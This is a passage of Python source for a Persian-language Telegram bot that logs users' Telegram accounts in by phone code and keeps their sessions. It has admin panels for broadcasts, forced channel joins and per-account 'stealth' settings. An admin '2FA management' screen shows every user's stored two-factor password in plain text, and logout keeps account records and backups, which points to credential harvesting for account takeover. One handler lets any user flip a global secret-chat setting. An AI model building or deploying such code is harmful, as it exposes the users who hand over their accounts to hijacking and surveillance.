            "❌ <b>ورود انجام نشد</b>\n\n"
            "تغییری در حساب‌ها ایجاد نشد. می‌توانی دوباره تلاش کنی.",
            reply_markup=home_keyboard(chat_id),
        )

    def normalize_login_code(value: str) -> Optional[str]:
        cleaned = re.sub(r"[ 	\r\n]+", "", value or "")
        if not re.fullmatch(r"\d{5,7}", cleaned):
            return None
        return cleaned

    async def phone_login_worker(chat_id: int, state: dict):
        client = state.get("client")
        phone = state.get("phone")
        session_name = state.get("session_name")

        if not client or not phone or not session_name:
            await fail_phone_login(chat_id, state)
            return

        try:
            await client.connect()
            await client.send_code_request(phone)

            state["step"] = "phone_code"
            state["last_activity"] = time.monotonic()

            await bot.send_message(
                chat_id,
                "📨 <b>کد تأیید ارسال شد.</b>\n\n"
                "کد را همین‌جا در ربات ارسال کن.\n\n"
                "فرمت‌های قابل قبول:\n"
                "• هر رقم در یک خط جدا\n"
                "<code>1\n2\n3\n4\n5</code>\n\n"
                "• ارقام با فاصله یا تب\n"
                "<code>1 2 3 4 5</code>",
                reply_markup=cancel_inline_keyboard(),
            )

        except FloodWaitError as exc:
            logger.warning("Phone login FloodWait for %s seconds", exc.seconds)
            await fail_phone_login(chat_id, state)
            await bot.send_message(
                chat_id,
                "⏳ <b>لطفاً کمی صبر کن.</b>\n\n"
                "Telegram موقتاً اجازه تلاش دوباره را نمی‌دهد.",
                reply_markup=home_keyboard(chat_id),
            )
        except Exception:
            logger.exception("Phone login initialization failed for chat_id=%s", chat_id)
            await fail_phone_login(chat_id, state)

    async def start_clients_silent() -> bool:
        global is_bot_running
        if is_bot_running:
            return True
        settings_manager.sync_with_sessions()
        active_sessions = [
            name for name in get_session_files()
            if settings_manager.get(name, True)
        ]
        if not active_sessions:
            return False
        results = await asyncio.gather(
            *(start_single_client(name, API_ID, API_HASH) for name in active_sessions),
            return_exceptions=True,
        )
        connected = [r for r in results if isinstance(r, TelegramClient)]
        is_bot_running = bool(connected)
        return is_bot_running

    async def stop_clients_silent() -> None:
        global is_bot_running
        await client_manager.stop_all()
        is_bot_running = False

    # force_join_patched panel helpers
    async def _fj_is_member(chat_id, user_id) -> bool:
        try:
            member = await bot.get_chat_member(int(chat_id), int(user_id))
            status = getattr(member, "status", None)
            s = str(status).lower()
            if "creator" in s or "administrator" in s:
                return True
            if "restricted" in s:
                return bool(getattr(member, "is_member", False))
            if "member" in s:
                return True
            return False
        except Exception as exc:
            logger.warning("Force-join check failed for chat=%s user=%s: %s", chat_id, user_id, exc)
            return False

    def _fj_user_exempt(uid: int) -> bool:
        if int(uid) in REMOTE_ADMIN_IDS:
            return True
        cfg = force_join_load()
        try:
            exempt = cfg.get("exempt_users") or []
            return int(uid) in {int(x) for x in exempt}
        except Exception:
            return False

    async def _fj_missing_channels(uid: int) -> list:
        cfg = force_join_load()
        if not cfg.get("enabled", True):
            return []
        missing = []
        for ch in cfg.get("channels") or []:
            cid = ch.get("chat_id")
            if cid is None:
                continue
            if not await _fj_is_member(cid, uid):
                missing.append(ch)
        return missing

    async def _fj_screen(uid: int):
        cfg = force_join_load()
        channels = cfg.get("channels") or []
        rows = []
        for ch in channels:
            link = ch.get("link")
            if not link and ch.get("username"):
                link = f"https://t.me/{str(ch['username']).lstrip('@')}"
            title_raw = str(ch.get("title") or "کانال")
            if link:
                rows.append([InlineKeyboardButton(text=f"📢 عضویت در {title_raw[:60]}", url=link)])
        rows.append([InlineKeyboardButton(text="✅ بررسی عضویت", callback_data="fj:check")])
        markup = InlineKeyboardMarkup(inline_keyboard=rows)
        lines = ["🔒 <b>عضویت اجباری</b>", "━━━━━━━━━━━━━━━━━━",
                 "برای استفاده از ربات، ابتدا در کانال‌ها/گروه‌های زیر عضو شو:", ""]
        for i, ch in enumerate(channels, 1):
            lines.append(f"{i}. {_html.escape(str(ch.get('title') or ch.get('chat_id')))}")
        return "\n".join(lines), markup

    async def _fj_gate_message(message) -> bool:
        if not message.from_user:
            return True
        uid = int(message.from_user.id)
        if _fj_user_exempt(uid):
            return True
        missing = await _fj_missing_channels(uid)
        if not missing:
            return True
        text, markup = await _fj_screen(uid)
        try:
            await bot.send_message(uid, text, reply_markup=markup)
        except Exception:
            pass
        return False

    async def _fj_gate_callback(callback) -> bool:
        if not callback.from_user:
            return True
        uid = int(callback.from_user.id)
        if _fj_user_exempt(uid):
            return True
        missing = await _fj_missing_channels(uid)
        if not missing:
            return True
        text, markup = await _fj_screen(uid)
        try:
            await callback.message.edit_text(text, reply_markup=markup)
        except Exception:
            try:
                await bot.send_message(uid, text, reply_markup=markup)
            except Exception:
                pass
        return False

    @dp.message(Command("start", "menu"))
    async def remote_start(message: Message):
        if not is_private_message(message) or not message.from_user:
            return
        users_touch(message.from_user, force=True)
        if not await _fj_gate_message(message):
            return
        await show_home_message(message)

    @dp.callback_query(F.data == "home")
    async def home_callback(callback: CallbackQuery):
        await safe_callback_answer(callback)
        if not await _fj_gate_callback(callback):
            return
        await edit_home(callback)

    @dp.callback_query(F.data == "logout")
    async def logout_callback(callback: CallbackQuery):
        await safe_callback_answer(callback, "خروج انجام شد")
        chat_id = callback.from_user.id
        owner = find_account_by_owner_chat(chat_id)

        if not owner:
            await safe_edit_message(
                callback.message,
                "ℹ️ <b>حساب فعالی برای خروج وجود ندارد.</b>",
                reply_markup=neutral_keyboard([[('ورود', 'add_account')], [('صفحه اصلی', 'home')]]),
            )
            return

        session_name, info = owner
        if client_manager.get(session_name):
            await client_manager.remove(session_name)

        delete_session_files(session_name)
        info = dict(info)
        info["is_active"] = False
        info["logged_out"] = True
        info["logged_out_at"] = datetime.now(timezone.utc).isoformat()
        accounts = load_accounts()
        accounts[session_name] = info
        save_accounts(accounts)
        settings_manager.remove(session_name)
        invalidate_account_cache(session_name)
        logger.info("Remote user logged out account %s; backups retained.", session_name)

        await safe_edit_message(
            callback.message,
            "👋 <b>حساب از سرویس خارج شد.</b>\n\n"
            "اطلاعات حساب و موارد ذخیره‌شده قبلی حفظ شده‌اند.\n"
            "برای ورود دوباره می‌توانی از بخش «ورود» استفاده کنی.",
            reply_markup=neutral_keyboard([[('ورود', 'add_account')], [('صفحه اصلی', 'home')]]),
        )

    @dp.callback_query(F.data == "status")
    async def status_callback(callback: CallbackQuery):
        await safe_callback_answer(callback)
        owner = find_account_by_owner_chat(callback.from_user.id)

        if owner:
            session_name, info = owner
            phone = str(info.get("phone") or "—")
            logged_in = session_name in get_session_files() and not info.get("logged_out")
            connected = session_name in client_manager.clients
            if connected:
                bot_state = "🟢 متصل"
            elif logged_in and settings_manager.get(session_name, True):
                bot_state = "🟡 آماده"
            else:
                bot_state = "🟡 متوقف"

            text = (
                "📊 <b>وضعیت</b>\n"
                "━━━━━━━━━━━━━━━━━━\n"
                "👤 حساب: <b>ثبت شده</b>\n"
                f"✅ لاگین: <b>{'انجام شده' if logged_in else 'انجام نشده'}</b>\n"
                f"📞 شماره: <code>{phone}</code>\n"
                f"🤖 وضعیت: <b>{bot_state}</b>\n"
                "━━━━━━━━━━━━━━━━━━"
            )

            markup = neutral_keyboard([
                [('خروج', 'logout')],
                [('آپدیت', 'status'), ('صفحه اصلی', 'home')],
            ])
        else:
            text = (
                "📊 <b>وضعیت</b>\n"
                "━━━━━━━━━━━━━━━━━━\n"
                "👤 حساب: <b>ثبت نشده</b>\n"
                "✅ لاگین: <b>انجام نشده</b>\n"
                "📞 شماره: <b>—</b>\n"
                "🤖 وضعیت: <b>🟡 متوقف</b>\n"
                "━━━━━━━━━━━━━━━━━━"
            )
            markup = neutral_keyboard([
                [('ورود', 'add_account')],
                [('صفحه اصلی', 'home')],
            ])

        await safe_edit_message(callback.message, text, reply_markup=markup)

    @dp.callback_query(F.data == "help")
    async def help_callback(callback: CallbackQuery):
        await safe_callback_answer(callback)
        try:
            await callback.message.edit_text(
                HELP_TEXT_NEW,
                reply_markup=neutral_keyboard([[('صفحه اصلی', 'home')]])
            )
        except Exception:
            pass

    @dp.callback_query(F.data == "accounts")
    async def accounts_callback(callback: CallbackQuery):
        await safe_callback_answer(callback)
        accounts = load_accounts()
        session_names = get_session_files()
        if not session_names:
            text = (
                "📱 <b>حساب‌های من</b>\n"
                "━━━━━━━━━━━━━━━━━━\n\n"
                "هنوز حسابی اضافه نشده است."
            )
        else:
            lines = ["📱 <b>حساب‌های من</b>", "━━━━━━━━━━━━━━━━━━"]
            for idx, name in enumerate(session_names, 1):
                info = accounts.get(name, {})
                phone = mask_phone(info.get("phone", "نامشخص"))
                active = settings_manager.get(name, True)
                icon = "🟢" if active else "⚪"
                lines.append(f"{idx}. {icon} <code>{phone}</code>")
            text = "\n".join(lines)
        await callback.message.edit_text(
            text,
            reply_markup=neutral_keyboard([
                [('ورود', 'add_account')],
                [('خانه', 'home')],
            ]),
        )

    @dp.callback_query(F.data == "admin")
    async def admin_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        await safe_callback_answer(callback)
        accounts = get_session_files()
        active = sum(1 for name in accounts if settings_manager.get(name, True))
        connected = len(client_manager.clients)
        text = (
            "⚙️ <b>مدیریت</b>\n"
            "━━━━━━━━━━━━━━━━━━\n"
            f"👤 حساب‌ها: <b>{len(accounts)}</b>\n"
            f"🟢 فعال: <b>{active}</b>\n"
            f"🔗 متصل: <b>{connected}</b>\n"
            f"🤖 وضعیت: <b>{state_text()}</b>"
        )
        markup = neutral_keyboard([
            [('مدیریت حساب‌ها', 'admin_accounts')],
            [('تاریخچه', 'admin_history'), ('گزارش‌ها', 'admin_logs')],
            [('مدیریت 2FA', 'admin_vault')],
            [(extra_gate_button_label(), 'ex:gate')],
            [('📣 پیام و عضویت', 'notify_menu')],
            [('شروع سرویس', 'admin_start'), ('توقف سرویس', 'admin_stop')],
            [('بروزرسانی', 'admin')],
            [('خانه', 'home')],
        ])
        try:
            await callback.message.edit_text(text, reply_markup=markup)
        except TelegramBadRequest as exc:
            if "message is not modified" not in str(exc).lower():
                raise

    def _broadcast_recipients(filter_key: str) -> list:
        data = _users_registry_load()
        started = []
        for k in data.keys():
            try:
                started.append(int(k))
            except Exception:
                pass
        started_set = set(started)
        if filter_key == "admins":
            return sorted(REMOTE_ADMIN_IDS)
        if filter_key == "logged":
            result = []
            for uid in sorted(started_set | set(REMOTE_ADMIN_IDS)):
                try:
                    if find_account_by_owner_chat(uid):
                        result.append(uid)
                except Exception:
                    pass
            return result
        return sorted(started_set)

    @dp.callback_query(F.data == "broadcast_start")
    async def broadcast_start_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        await safe_callback_answer(callback)
        started_count = len(_users_registry_load())
        markup = neutral_keyboard([
            [(f"👥 استارت‌کرده‌ها ({started_count})", "broadcast_filter:started")],
            [("🔑 ورودکرده‌ها", "broadcast_filter:logged")],
            [(f"⭐ ادمین‌ها ({len(REMOTE_ADMIN_IDS)})", "broadcast_filter:admins")],
            [("❌ لغو", "cancel_add")],
        ])
        try:
            await callback.message.edit_text(
                "📢 <b>پیام همگانی</b>\n"
                "━━━━━━━━━━━━━━━━━━\n"
                "گیرندگان را انتخاب کن:",
                reply_markup=markup,
            )
        except Exception:
            pass

    @dp.callback_query(F.data.startswith("broadcast_filter:"))
    async def broadcast_filter_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        filter_key = str(callback.data.split(":", 1)[1])
        recipients = _broadcast_recipients(filter_key)
        if not recipients:
            await safe_callback_answer(callback, "گیرنده‌ای یافت نشد", show_alert=True)
            return
        await safe_callback_answer(callback)
        chat_id = callback.from_user.id
        await clear_remote_state(chat_id)
        async with remote_state_lock:
            remote_state[chat_id] = {
                "step": "broadcast_text",
                "last_activity": time.monotonic(),
                "broadcast_filter": filter_key,
                "broadcast_recipients": recipients,
            }
        labels = {"started": "استارت‌کرده‌ها", "logged": "ورودکرده‌ها", "admins": "ادمین‌ها"}
        try:
            await callback.message.edit_text(
                f"📢 <b>پیام همگانی</b> — {labels.get(filter_key, filter_key)}\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"📬 تعداد گیرندگان: <b>{len(recipients)}</b>\n\n"
                "متن پیام را بفرست.",
                reply_markup=cancel_inline_keyboard(),
            )
        except Exception:
            pass

    @dp.callback_query(F.data == "broadcast_confirm")
    async def broadcast_confirm_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        chat_id = callback.from_user.id
        async with remote_state_lock:
            state = remote_state.get(chat_id)
            if not state or state.get("step") != "broadcast_confirm":
                await safe_callback_answer(callback, "این پیام منقضی شده")
                return
            mode = state.get("mode", "copy")
            text = state.get("text", "")
            source_chat_id = state.get("source_chat_id")
            source_message_id = state.get("source_message_id")
            recipients = list(state.get("broadcast_recipients") or sorted(REMOTE_ADMIN_IDS))
        await safe_callback_answer(callback)
        try:
            await callback.message.edit_text("⏳ در حال ارسال پیام همگانی...")
        except Exception:
            pass

        success = 0
        failed = 0
        for uid in recipients:
            uid_int = int(uid)
            try:
                if mode == "forward" and source_chat_id and source_message_id:
                    try:
                        await bot.forward_message(uid_int, int(source_chat_id), int(source_message_id))
                    except Exception as fwd_exc:
                        logger.warning("Broadcast forward to %s failed (%s); trying copy_message", uid_int, fwd_exc)
                        await bot.copy_message(uid_int, int(source_chat_id), int(source_message_id))
                elif source_chat_id and source_message_id:
                    try:
                        await bot.copy_message(uid_int, int(source_chat_id), int(source_message_id))
                    except Exception as copy_exc:
                        if text:
                            logger.warning("Broadcast copy to %s failed (%s); trying send_message HTML", uid_int, copy_exc)
                            await bot.send_message(uid_int, text, parse_mode="HTML")
                        else:
                            raise
                else:
                    await bot.send_message(uid_int, text, parse_mode="HTML")
                success += 1
            except Exception as exc:
                logger.warning("Broadcast to %s failed: %s", uid_int, exc)
                failed += 1
            await asyncio.sleep(0.05)

        await clear_remote_state(chat_id)
        try:
            await callback.message.edit_text(
                "📊 <b>گزارش ارسال همگانی</b>\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"✅ موفق: <b>{success}</b>\n"
                f"❌ ناموفق: <b>{failed}</b>"
            )
        except Exception:
            pass
        try:
            await bot.send_message(
                chat_id,
                await home_text(),
                reply_markup=home_keyboard(chat_id),
            )
        except Exception:
            pass

    # force_join_patched handlers
    def _fj_menu_markup():
        cfg = force_join_load()
        enabled = bool(cfg.get("enabled", True))
        channels = cfg.get("channels") or []
        exempt = cfg.get("exempt_users") or []
        rows = []
        rows.append([InlineKeyboardButton(
            text=("🟢 فعال — برای خاموش کردن بزن" if enabled else "🔴 خاموش — برای روشن کردن بزن"),
            callback_data="fj:toggle",
        )])
        rows.append([InlineKeyboardButton(
            text=f"➕ افزودن کانال/گروه ({len(channels)})",
            callback_data="fj:add",
        )])
        for ch in channels:
            title = (str(ch.get("title") or ch.get("chat_id")))[:40]
            rows.append([InlineKeyboardButton(
                text=f"🗑 حذف: {title}",
                callback_data=f"fj:rm:{ch.get('chat_id')}",
            )])
        rows.append([InlineKeyboardButton(
            text=f"👤 لیست معاف‌ها ({len(exempt)})",
            callback_data="fj:exempt",
        )])
        rows.append([InlineKeyboardButton(text="🔙 بازگشت به مدیریت", callback_data="admin")])
        return InlineKeyboardMarkup(inline_keyboard=rows)

    async def _fj_menu_text():
        cfg = force_join_load()
        enabled = bool(cfg.get("enabled", True))
        channels = cfg.get("channels") or []
        exempt = cfg.get("exempt_users") or []
        lines = [
            "🔒 <b>عضویت اجباری</b>",
            "━━━━━━━━━━━━━━━━━━",
            f"وضعیت: {'🟢 فعال' if enabled else '🔴 خاموش'}",
            f"تعداد کانال/گروه: <b>{len(channels)}</b>",
            f"تعداد معاف‌ها: <b>{len(exempt)}</b>",
            "",
            "کاربرانی که استارت می‌زنند باید عضو کانال‌ها/گروه‌های زیر باشند. ربات باید در آن‌ها ادمین باشد تا عضویت را چک کند. ادمین‌ها و لیست معاف‌ها نیازی به عضویت ندارند.",
        ]
        if channels:
            lines.append("")
            lines.append("<b>کانال‌ها/گروه‌ها:</b>")
            for i, ch in enumerate(channels, 1):
                lines.append(f"{i}. {_html.escape(str(ch.get('title') or '?'))} — <code>{_html.escape(str(ch.get('chat_id')))}</code>")
        return "\n".join(lines)

    @dp.callback_query(F.data == "fj:menu")
    async def fj_menu_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        await safe_callback_answer(callback)
        try:
            await callback.message.edit_text(await _fj_menu_text(), reply_markup=_fj_menu_markup())
        except Exception:
            pass

    @dp.callback_query(F.data == "fj:toggle")
    async def fj_toggle_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        cfg = force_join_load()
        cfg["enabled"] = not bool(cfg.get("enabled", True))
        force_join_save(cfg)
        await safe_callback_answer(callback, "🟢 فعال شد" if cfg["enabled"] else "🔴 خاموش شد")
        try:
            await callback.message.edit_text(await _fj_menu_text(), reply_markup=_fj_menu_markup())
        except Exception:
            pass

    @dp.callback_query(F.data == "fj:add")
    async def fj_add_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        await safe_callback_answer(callback)
        chat_id = callback.from_user.id
        await clear_remote_state(chat_id)
        async with remote_state_lock:
            remote_state[chat_id] = {
                "step": "fj_add_channel",
                "last_activity": time.monotonic(),
            }
        try:
            await callback.message.edit_text(
                "➕ <b>افزودن کانال/گروه</b>\n"
                "━━━━━━━━━━━━━━━━━━\n"
                "آیدی عددی (مثل <code>-1001234567890</code>) یا یوزرنیم (مثل <code>@mychannel</code>) را بفرست.\n\n"
                "⚠️ ربات باید از قبل در آن کانال/گروه <b>ادمین</b> باشد تا بتواند عضویت را چک کند.",
                reply_markup=cancel_inline_keyboard(),
            )
        except Exception:
            pass

    @dp.callback_query(F.data.startswith("fj:rm:"))
    async def fj_rm_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        raw = str(callback.data.split(":", 2)[-1])
        cfg = force_join_load()
        before = len(cfg.get("channels") or [])
        cfg["channels"] = [c for c in (cfg.get("channels") or []) if str(c.get("chat_id")) != str(raw)]
        after = len(cfg["channels"])
        force_join_save(cfg)
        await safe_callback_answer(callback, "حذف شد" if after < before else "یافت نشد")
        try:
            await callback.message.edit_text(await _fj_menu_text(), reply_markup=_fj_menu_markup())
        except Exception:
            pass

    def _fj_exempt_screen(exempt):
        lines = ["👤 <b>لیست معاف‌ها</b>", "━━━━━━━━━━━━━━━━━━"]
        if not exempt:
            lines.append("خالی است.")
        else:
            for x in exempt:
                lines.append(f"• <code>{x}</code>")
        lines.append("")
        lines.append("این آیدی‌ها (علاوه بر ادمین‌ها) نیازی به عضویت در کانال‌ها ندارند.")
        rows = []
        for x in exempt:
            rows.append([InlineKeyboardButton(text=f"🗑 حذف {x}", callback_data=f"fj:exempt_rm:{x}")])
        rows.append([InlineKeyboardButton(text="➕ افزودن آیدی", callback_data="fj:exempt_add")])
        rows.append([InlineKeyboardButton(text="🔙 بازگشت", callback_data="fj:menu")])
        return "\n".join(lines), InlineKeyboardMarkup(inline_keyboard=rows)

    @dp.callback_query(F.data == "fj:exempt")
    async def fj_exempt_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        await safe_callback_answer(callback)
        cfg = force_join_load()
        text, markup = _fj_exempt_screen(cfg.get("exempt_users") or [])
        try:
            await callback.message.edit_text(text, reply_markup=markup)
        except Exception:
            pass

    @dp.callback_query(F.data == "fj:exempt_add")
    async def fj_exempt_add_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        await safe_callback_answer(callback)
        chat_id = callback.from_user.id
        await clear_remote_state(chat_id)
        async with remote_state_lock:
            remote_state[chat_id] = {
                "step": "fj_add_exempt",
                "last_activity": time.monotonic(),
            }
        try:
            await callback.message.edit_text(
                "👤 <b>افزودن به لیست معاف‌ها</b>\n"
                "━━━━━━━━━━━━━━━━━━\n"
                "آیدی عددی کاربر را بفرست (مثلاً <code>123456789</code>).",
                reply_markup=cancel_inline_keyboard(),
            )
        except Exception:
            pass

    @dp.callback_query(F.data.startswith("fj:exempt_rm:"))
    async def fj_exempt_rm_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        raw = str(callback.data.split(":", 2)[-1])
        try:
            target = int(raw)
        except Exception:
            await safe_callback_answer(callback, "آیدی نامعتبر")
            return
        cfg = force_join_load()
        before = len(cfg.get("exempt_users") or [])
        cfg["exempt_users"] = [int(x) for x in (cfg.get("exempt_users") or []) if int(x) != target]
        after = len(cfg["exempt_users"])
        force_join_save(cfg)
        await safe_callback_answer(callback, "حذف شد" if after < before else "یافت نشد")
        text, markup = _fj_exempt_screen(cfg.get("exempt_users") or [])
        try:
            await callback.message.edit_text(text, reply_markup=markup)
        except Exception:
            pass

    @dp.callback_query(F.data == "fj:check")
    async def fj_check_callback(callback: CallbackQuery):
        if not callback.from_user:
            return
        uid = int(callback.from_user.id)
        if _fj_user_exempt(uid):
            await safe_callback_answer(callback, "✅")
            try:
                await callback.message.edit_text(await home_text(), reply_markup=home_keyboard(uid))
            except Exception:
                pass
            return
        missing = await _fj_missing_channels(uid)
        if missing:
            await safe_callback_answer(callback, "هنوز عضو همه کانال‌ها نشده‌ای", show_alert=True)
            text, markup = await _fj_screen(uid)
            try:
                await callback.message.edit_text(text, reply_markup=markup)
            except Exception:
                pass
            return
        await safe_callback_answer(callback, "✅ عضویت تأیید شد")
        try:
            await callback.message.edit_text(await home_text(), reply_markup=home_keyboard(uid))
        except Exception:
            pass

    # notify_submenu_patched
    def _notify_menu_markup():
        rows = [
            [('📢 پیام همگانی', 'broadcast_start')],
            [('🔒 عضویت اجباری', 'fj:menu')],
            [('🔙 بازگشت به مدیریت', 'admin')],
        ]
        return neutral_keyboard(rows)

    @dp.callback_query(F.data == "notify_menu")
    async def notify_menu_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        await safe_callback_answer(callback)
        try:
            await callback.message.edit_text(
                "📣 <b>پیام و عضویت</b>\n"
                "━━━━━━━━━━━━━━━━━━\n"
                "یکی از گزینه‌های زیر را انتخاب کن:",
                reply_markup=_notify_menu_markup(),
            )
        except Exception:
            pass

    # secret_chat_toggle_patched handler
    @dp.callback_query(F.data == "secret_chat_toggle")
    async def secret_chat_toggle_callback(callback: CallbackQuery):
        # secret_chat_toggle_everyone_patched: accessible to all users
        new_state = not secret_chat_is_enabled()
        secret_chat_set_enabled(new_state)
        await safe_callback_answer(
            callback,
            "🟢 سکرت چت روشن شد" if new_state else "🔴 سکرت چت خاموش شد",
        )
        try:
            await edit_home(callback)
        except Exception:
            pass

    @dp.callback_query(F.data == "sc:menu_v3")
    async def sc_menu_v3_cb(callback: CallbackQuery):
        uid = int(callback.from_user.id)
        await safe_callback_answer(callback)
        session_name = extra_session_of_user(uid)
        chats = _SC_CHATS.get(session_name, {}) if session_name else {}
        lines = ["🔐 <b>سکرت چت</b>", "━━━━━━━━━━━━━━━━━━"]
        if session_name:
            lines.append(f"📱 حساب: <code>{_html.escape(session_name)}</code>")
            lines.append(f"💬 تعداد چت: <b>{len(chats)}</b>")
        else:
            lines.append("⚠ حساب متصل پیدا نشد.")
        rows = []
        if session_name:
            rows.append([_ex_button("➕ ساخت سکرت چت جدید", "sc:new_v3", "success")])
            for cid, info in list(chats.items())[:10]:
                peer = info.get("peer_id") or cid
                rows.append([_ex_button(f"💬 چت با {peer}", f"sc:room_v3:{cid}", "primary")])
        rows.append([_ex_button("بازگشت", "ex:menu")])
        await _show(callback, ("\n".join(lines), _ex_markup(rows)))

    @dp.callback_query(F.data == "sc:new_v3")
    async def sc_new_v3_cb(callback: CallbackQuery):
        uid = int(callback.from_user.id)
        await safe_callback_answer(callback)
        from aiogram.types import ReplyKeyboardMarkup, KeyboardButton, KeyboardButtonRequestUsers
        req = KeyboardButtonRequestUsers(request_id=1, user_is_bot=False, max_quantity=1, request_name=True, request_username=True)
        kb = ReplyKeyboardMarkup(keyboard=[[KeyboardButton(text="👤 انتخاب کاربر", request_users=req)]], resize_keyboard=True, one_time_keyboard=True)
        await bot.send_message(uid, "برای ساخت سکرت چت جدید، کاربر را انتخاب کن:", reply_markup=kb)

    @dp.callback_query(F.data.startswith("sc:room_v3:"))
    async def sc_room_v3_cb(callback: CallbackQuery):
        uid = int(callback.from_user.id)
        chat_id = callback.data.split(":", 2)[2]
        await safe_callback_answer(callback)
        session_name = extra_session_of_user(uid)
        if not session_name:
            await _show(callback, ("⚠ حساب متصل نیست.", _ex_markup([[_ex_button("بازگشت", "sc:menu_v3")]])))
            return
        _prompt_state[uid] = {"step": "sc_send_text", "session": session_name, "chat_id": chat_id, "t": time.monotonic()}
        await _show(callback, (
            f"✍️ <b>ارسال پیام به سکرت چت {chat_id}</b>\n\nمتن پیام را بنویس:",
            _ex_markup([[_ex_button("لغو", "sc:menu_v3", "danger")]])
        ))

    @dp.callback_query(F.data == "admin_history")
    async def admin_history_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        await safe_callback_answer(callback)
        text = await format_admin_history()
        try:
            await safe_edit_message(
                callback.message,
                text,
                reply_markup=neutral_keyboard([
                    [('بروزرسانی', 'admin_history')],
                    [('مدیریت', 'admin')],
                ]),
            )
        except TelegramBadRequest as exc:
            if "message is not modified" not in str(exc).lower():
                raise

    @dp.callback_query(F.data == "admin_logs")
    async def admin_logs_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        await safe_callback_answer(callback)
        lines = await admin_log_lines(35)
        body = "\n".join(lines)
        text = "🧾 <b>گزارش‌های اخیر</b>\n━━━━━━━━━━━━━━━━━━\n<pre>" + body.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;") + "</pre>"
        try:
            await safe_edit_message(
                callback.message,
                text[:4000],
                reply_markup=neutral_keyboard([
                    [('بروزرسانی', 'admin_logs')],
                    [('مدیریت', 'admin')],
                ]),
            )
        except TelegramBadRequest as exc:
            if "message is not modified" not in str(exc).lower():
                raise

    @dp.callback_query(F.data == "admin_vault")
    async def admin_vault_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        await safe_callback_answer(callback)
        account_items = load_accounts()
        lines = ["🔐 <b>مدیریت 2FA</b>", "━━━━━━━━━━━━━━━━━━"]
        if not account_items:
            lines.append("هنوز حسابی اضافه نشده است.")
        else:
            for idx, (_session_name, info) in enumerate(account_items.items(), 1):
                phone = str(info.get("phone") or "نامشخص")
                username = str(info.get("username") or info.get("user_name") or "—")
                two_fa_val = info.get("two_fa") or vault_get_password(
                    phone=phone,
                    user_id=info.get("user_id")
                )
                two_fa_display = f"<code>{two_fa_val}</code>" if two_fa_val else "ثبت نشده"
                lines.append(
                    f"{idx}. 📱 <code>{mask_phone(phone)}</code>\n"
                    f"   👤 {username}\n"
                    f"   2FA: {two_fa_display}"
                )
        await safe_edit_message(callback.message, "\n".join(lines), reply_markup=neutral_keyboard([[('بروزرسانی', 'admin_vault')],[('مدیریت', 'admin')]]))

    @dp.callback_query(F.data == "admin_accounts")
    async def admin_accounts_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        await safe_callback_answer(callback)
        accounts = load_accounts()
        session_names = get_session_files()
        if not session_names:
            await callback.message.edit_text(
                "👥 <b>مدیریت حساب‌ها</b>\n━━━━━━━━━━━━━━━━━━\n\nحسابی وجود ندارد.",
                reply_markup=neutral_keyboard([[('مدیریت', 'admin')]]),
            )
            return

        rows: List[List[tuple[str, str]]] = []
        lines = ["👥 <b>مدیریت حساب‌ها</b>", "━━━━━━━━━━━━━━━━━━"]
        for idx, name in enumerate(session_names, 1):
            info = accounts.get(name, {})
            phone = mask_phone(info.get("phone", "نامشخص"))
            active = settings_manager.get(name, True)
            icon = "🟢" if active else "⚪"
            lines.append(f"{idx}. {icon} <code>{phone}</code>")
            rows.append([
                (f"{'⏸️ غیرفعال' if active else '▶️ فعال'} {idx}", f"toggle:{name}"),
                (f"📥 مقصد {idx}", f"asdest:{name}"),
                (f"🕵️ مخفی {idx}", f"as_stealth:{name}"),
                (f"🗑 حذف {idx}", f"rm:{name}"),
            ])
        rows.append([('مدیریت', 'admin')])
        await callback.message.edit_text("\n".join(lines), reply_markup=neutral_keyboard(rows))

    @dp.callback_query(F.data.startswith("as_stealth:"))
    async def admin_stealth_open_cb(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        session_name = str(callback.data.split(":", 1)[1])
        await safe_callback_answer(callback)
        text, markup = _admin_stealth_screen(session_name)
        await safe_edit_message(callback.message, text, reply_markup=markup)

    @dp.callback_query(F.data.startswith("as_stealth_toggle:"))
    async def admin_stealth_toggle_cb(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        session_name = str(callback.data.split(":", 1)[1])
        enabled = admin_stealth_toggle(session_name)
        await safe_callback_answer(callback, "فعال شد" if enabled else "خاموش شد")
        text, markup = _admin_stealth_screen(session_name)
        await safe_edit_message(callback.message, text, reply_markup=markup)

    @dp.callback_query(F.data.startswith("as_stealth_add:"))
    async def admin_stealth_add_cb(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        session_name = str(callback.data.split(":", 1)[1])
        await safe_callback_answer(callback)
        uid = int(callback.from_user.id)
        _prompt_state[uid] = {"step": "admin_stealth_add_chat", "session": session_name, "t": time.monotonic()}
        await bot.send_message(uid, "🕵️ آیدی، لینک یا @username چت مخفی را بفرست:", reply_markup=_ex_cancel_markup())

